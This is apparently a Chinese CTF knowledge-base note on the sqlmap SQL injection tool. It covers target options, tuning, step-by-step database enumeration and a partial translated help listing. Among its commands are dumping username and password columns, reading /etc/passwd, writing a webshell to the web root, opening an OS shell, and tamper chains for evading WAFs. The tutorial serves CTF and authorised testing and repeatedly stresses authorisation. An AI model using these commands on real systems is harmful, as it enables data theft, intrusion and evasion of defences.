---
aliases:
  - "/knowledge/04-tools-systems/kali/sqlmap/"
---
# sqlmap

- 平台：Kali Linux（SSH: 192.168.70.145）
- 使用领域：CTF Web / SQL 注入
- 主要用途：自动化 SQL 注入检测与利用工具，可枚举库表、dump 数据、读写文件。
- 工具位置：`/usr/bin/sqlmap`
- 当前状态：已在 Kali SSH 环境中确认
- 来源线索：`比赛环境手册/tool/sqlmap.md`

## 比赛中怎么用

sqlmap 的核心价值是：自动化 SQL 注入检测与利用工具，可枚举库表、dump 数据、读写文件。 比赛时先确认输入文件、目标地址、凭据和权限，再逐步增加参数。

## 常用命令

```bash
sqlmap -r request.txt --batch
```
```bash
sqlmap -u "http://target/?id=1" -p id --dbs
```

## 参数说明

- 目标输入：`-u`、`-r`、`-m`、`--data`、`--cookie`。
- 测试控制：`--level`、`--risk`、`--technique`、`-p`、`--skip`、`--dbms`、`--tamper`。
- 枚举导出：`--dbs`、`--tables`、`--columns`、`--dump`、`-D`、`-T`、`-C`。
完整命令行参数以本节下方“完整参数帮助输出”为准；参数名保留工具原始写法，中文说明用于快速判断比赛场景。GUI 工具如果没有命令行帮助，会在这里标注入口和使用方式。
### 一、环境准备与基础认知

SQLMap 支持 Python 2.7 与 3.x，Kali Linux 已预装。其他系统可通过 Git 克隆仓库运行。[](https://cloud.baidu.com/article/3584559#1)[](https://github.com/sqlmapproject/sqlmap/blob/0e3c13741aecc42dce4536d8a11d832c074d0fb5/README.md)

**核心原则**：在自动化或脚本调用中，务必加入 `--batch` 参数，让工具遇到交互提示时自动选择默认选项，避免流程卡死。[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)

基础语法结构如下：

```bash
sqlmap -u "<目标URL>" [选项]
```

---

### 二、目标指定：从 URL 到原始请求

SQLMap 支持多种方式定位注入点，选择取决于你手头的信息。

**1. 直接指定 URL（GET 请求）**  
最基础的用法，适用于参数在 URL 中的场景：
```bash
sqlmap -u "http://target.com/page.php?id=1" --batch
```

若 URL 中有多个参数，可用 `-p` 精确指定要测试的参数，避免无效探测：[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)

```bash
sqlmap -u "http://target.com/page.php?id=1&cat=2" -p id --batch
```

**2. POST 请求数据**  
使用 `--data` 传入 POST 体：

```bash
sqlmap -u "http://target.com/login.php" --data="user=admin&pass=test" -p pass --batch
```

**3. 从文件加载原始请求（推荐）**  
当请求包含复杂头部、Cookie 或 CSRF Token 时，最可靠的方式是在 Burp Suite 中抓包，保存为文本文件（如 `request.txt`），然后用 `-r` 加载：

```bash
sqlmap -r request.txt -p id --batch
```

这种方式能完整保留认证上下文，避免手动拼接遗漏。[](https://www.kali.org/tools/sqlmap/)[](https://cloud.tencent.com.cn/developer/article/2598893?policyId=1003#1)

**4. 自动解析表单**  
若不确定参数，可让 SQLMap 自动爬取页面表单：

```bash
sqlmap -u "http://target.com/login.php" --forms --batch
```

---

### 三、检测调优：控制强度与风险

默认配置较为保守。根据目标响应和防护情况，可调整以下参数。

|参数|作用|建议|
|---|---|---|
|`--level`|测试深度（1-5，默认1）|从 1 或 2 起步。若未发现注入点，再逐步提升至 3-5，会增加测试的参数位置和 Payload 数量[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)|
|`--risk`|风险等级（1-3，默认1）|**保持为 1**，除非明确需要测试基于 `UPDATE` 等可能修改数据的 Payload。风险 3 可能对目标数据造成破坏[](https://www.kali.org/tools/sqlmap/)[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)|
|`--technique`|指定注入技术|字母含义：`B` 布尔盲注、`E` 报错、`U` 联合查询、`S` 堆叠、`T` 时间盲注、`Q` 内联。例如仅测时间盲注：`--technique=T`[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)[](https://hacktricks.wiki/en/pentesting-web/sql-injection/sqlmap.html)|
|`--dbms`|强制指定数据库类型|已知后端为 MySQL 时加 `--dbms=mysql`，可跳过指纹识别，提速并减少噪音[](https://www.kali.org/tools/sqlmap/)[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)|
|`--flush-session`|清除会话缓存|修改了请求文件或参数后重测，或结果与手工验证不符时使用，强制重新开始[](https://www.kali.org/tools/sqlmap/)[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)|

---

### 四、数据枚举：从库名到数据行

确认注入点后，按层级逐步提取数据。**建议从窄范围开始，避免直接 `--dump-all`**。

**第一步：获取基本信息**

```bash
sqlmap -r request.txt --batch --current-db --current-user --is-dba
```

这会告诉你当前数据库名、连接用户以及是否具备 DBA 权限，帮助判断后续可利用的深度。[](https://www.kali.org/tools/sqlmap/)[](https://pentesterlab.com/glossary/sqlmap#1)

**第二步：列出数据库**

```bash
sqlmap -r request.txt --batch --dbs
```

**第三步：列出指定库的表**

```bash
sqlmap -r request.txt --batch -D <库名> --tables
```

**第四步：列出指定表的列**

```bash
sqlmap -r request.txt --batch -D <库名> -T <表名> --columns
```

**第五步：导出指定列的数据**

```bash
sqlmap -r request.txt --batch -D <库名> -T <表名> -C "username,password" --dump
```

使用 `-C` 精确指定列，比导出整表更高效且对目标影响更小。[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md#1)

---

### 五、进阶利用：文件与系统权限

仅在确认具备相应权限（如 DBA、`FILE` 权限）且授权范围允许时使用。

**读取服务器文件**：

```bash
sqlmap -r request.txt --batch --file-read="/etc/passwd"
```

**写入文件（如 WebShell）**：

```bash
sqlmap -r request.txt --batch --file-write="local_shell.php" --file-dest="/var/www/html/shell.php"
```

**获取操作系统 Shell**：

```bash
sqlmap -r request.txt --batch --os-shell
```

注意：`--os-shell` 会在目标上创建后门文件，属于高侵入性操作，仅在明确许可的渗透测试中使用。[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)[](https://pentesterlab.com/glossary/sqlmap#1)

---

### 六、规避 WAF 与过滤

当目标存在 Web 应用防火墙或输入过滤时，默认 Payload 可能被拦截。`--tamper` 脚本会对 Payload 进行变形。

**常用组合**（按逗号分隔）：

```bash
sqlmap -r request.txt --batch --tamper="space2comment,randomcase,between"
```

- `space2comment`：将空格替换为 `/**/`，绕过空格过滤。[](https://cloud.tencent.com.cn/developer/article/2598893?policyId=1003#1)
    
- `randomcase`：随机大小写关键字（如 `SeLeCt`），绕过简单关键字匹配。[](https://cloud.tencent.com.cn/developer/article/2598893?policyId=1003#1)
    
- `between`：用 `BETWEEN` 替代大于/小于符号。[](https://pentesterlab.com/glossary/sqlmap#1)
    

若不确定 WAF 类型，可先尝试 `--random-agent` 配合基础 tamper 链，观察是否仍被拦截，再逐步调整。

---

### 七、常见问题排查

|现象|可能原因与处理|
|---|---|
|扫描卡在时间盲注检测|网络延迟导致误判。增加 `--time-sec=8` 并降低 `--threads`（如 3）[](https://github.com/samugit83/redamon/blob/046921e65f7168bbc15946a257df4d14663e9b56/agentic/skills/tooling/sqlmap.md#1)|
|明明存在注入却检测不到|尝试提升 `--level`，或用 `--flush-session` 清除旧缓存后重试[](https://github.com/zyrexnn/cybermes/blob/657b5b27947cc614cc4b2f3752efa86f58317099/knowledge/strix-skills/tooling/sqlmap.md)|
|POST 请求全部返回登录页/拒绝|检查 `--cookie` 或 `-r` 文件中的 Session/Token 是否已过期，更新后重试|
|枚举数据时权限不足|当前数据库用户可能无权读取系统表或目标表，尝试 `--current-user` 和 `--privileges` 确认权限范围[](https://github.com/sqlmapproject/sqlmap/wiki/FAQ#1)|

---

**最后提醒**：`--risk=3` 和 `--dump-all` 应视为“核选项”，仅在授权明确、且你完全清楚潜在影响时使用。日常检测中，保持 `--level=2 --risk=1` 并配合精确的 `-p` 与 `-C` 参数，是效率与安全之间较好的平衡。
## 完整参数帮助输出

### sqlmap -hh --disable-coloring

```text
___
__H__
___ ___[(]_____ ___ ___  {1.10.3#stable}
|_ -| . ["]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
|_|V...       |_|   https://sqlmap.org

用法：python3 sqlmap [选项]

选项：
-h, --help            显示基本帮助信息并退出  
-hh                   显示高级帮助信息并退出  
--version             显示程序版本号并退出  
-v VERBOSE            详细程度：0-6（默认为1）

目标：
必须至少提供以下选项之一以定义目标：

-u URL, --url=URL    目标URL（例如："http://www.site.com/vuln.php?id=1"）  
-d DIRECT         直接数据库连接的连接字符串  
-l LOGFILE        从Burp或WebScarab代理日志文件中解析目标  
-m BULKFILE       从文本文件中扫描多个目标  
-r REQUESTFILE     从文件加载HTTP请求  
-g GOOGLEDORK      将Google dork结果处理为目标URL  
-c CONFIGFILE      从配置INI文件加载选项

请求：
这些选项可用于指定连接目标URL的方式：

-A AGENT, --user..  HTTP User-Agent 头部值  
-H HEADER, --hea..  额外的头部信息（例如 "X-Forwarded-For: 127.0.0.1"）  
--method=METHOD     强制使用指定的HTTP方法（例如 PUT）  
--data=DATA         通过POST发送的数据字符串（例如 "id=1"）  
--param-del=PARA..  用于分割参数值的字符（例如 &）  
--cookie=COOKIE     HTTP Cookie头部值（例如 "PHPSESSID=a8d127e.."）  
--cookie-del=COO..  用于分割Cookie值的字符（例如 ;）  
--live-cookies=L..  用于加载最新值的Live Cookies文件  
--load-cookies=L..  包含Netscape/wget格式Cookie的文件  
--drop-set-cookie   忽略响应中的Set-Cookie头部  
--http1.0           使用HTTP 1.0版本（旧版）  
--http2             使用HTTP 2版本（实验性）  
--mobile            通过HTTP User-Agent头部模拟智能手机  
--random-agent      随机选择HTTP User-Agent头部值  
--host=HOST         HTTP Host头部值  
--referer=REFERER   HTTP Referer头部值  
--headers=HEADERS   额外的头部信息（例如 "Accept-Language: fr\nETag: 123"）  
--auth-type=AUTH..  HTTP 认证类型（Basic、Digest、Bearer 等）  
--auth-cred=AUTH..  HTTP 认证凭据（用户名:密码）  
--auth-file=AUTH..  HTTP 认证 PEM 证书/私钥文件  
--abort-code=ABO..  当出现（问题）HTTP 错误代码时终止连接（例如 401）  
--ignore-code=IG..  忽略（问题）HTTP 错误代码（例如 401）  
--ignore-proxy      忽略系统默认的代理设置  
--ignore-redirects  忽略重定向尝试  
--ignore-timeouts   忽略连接超时  
--proxy=PROXY       使用代理连接目标 URL  
--proxy-cred=PRO..  代理认证凭据（用户名:密码）  
--proxy-file=PRO..  从文件加载代理列表  
--proxy-freq=PRO..  在切换代理列表之间请求的间隔次数  
--tor               使用 Tor 匿名网络  
--tor-port=TORPORT  设置非默认的 Tor 代理端口  
--tor-type=TORTYPE  设置 Tor 代理类型（HTTP、SOCKS4 或 SOCKS5，默认）  
--check-tor         检查是否正确使用了 Tor  
--delay=DELAY       每次 HTTP 请求之间的延迟（秒）  
--timeout=TIMEOUT   连接超时前等待的时间（默认 30 秒）  
--retries=RETRIES   连接超时时重试次数（默认 3）
--retry-on=RETRYON  当请求内容匹配正则表达式时重试（例如：“drop”）
--randomize=RPARAM  随机更改指定参数的值
--safe-url=SAFEURL  测试期间频繁访问的URL地址
--safe-post=SAFE..  向安全URL发送的POST数据
--safe-req=SAFER..  从文件加载安全HTTP请求
--safe-freq=SAFE..  访问安全URL之间的常规请求
--skip-urlencode    跳过有效负载数据的URL编码
--skip-xmlencode    跳过SOAP/XML格式下有效负载数据的安全编码
--csrf-token=CSR..  用于存储反CSRF令牌的参数
--csrf-url=CSRFURL  提取反CSRF令牌时访问的URL地址
--csrf-method=CS..  在访问反CSRF令牌页面时使用的HTTP方法
--csrf-data=CSRF..  在访问反CSRF令牌页面时发送的POST数据
--csrf-retries=C..  反CSRF令牌获取的重试次数（默认0）
--force-ssl         强制使用SSL/HTTPS
--chunked           使用HTTP分块传输编码（POST）请求
--hpp               使用HTTP参数污染方法
--eval=EVALCODE     在请求前执行提供的Python代码（例如：“import hashlib;id2=hashlib.md5(id).hexdigest()”）

优化：
这些选项可用于优化 sqlmap 的性能：

-o                  启用所有优化开关  
--predict-output    预测常见查询的输出  
--keep-alive        使用持久化的 HTTP 连接  
--null-c



```
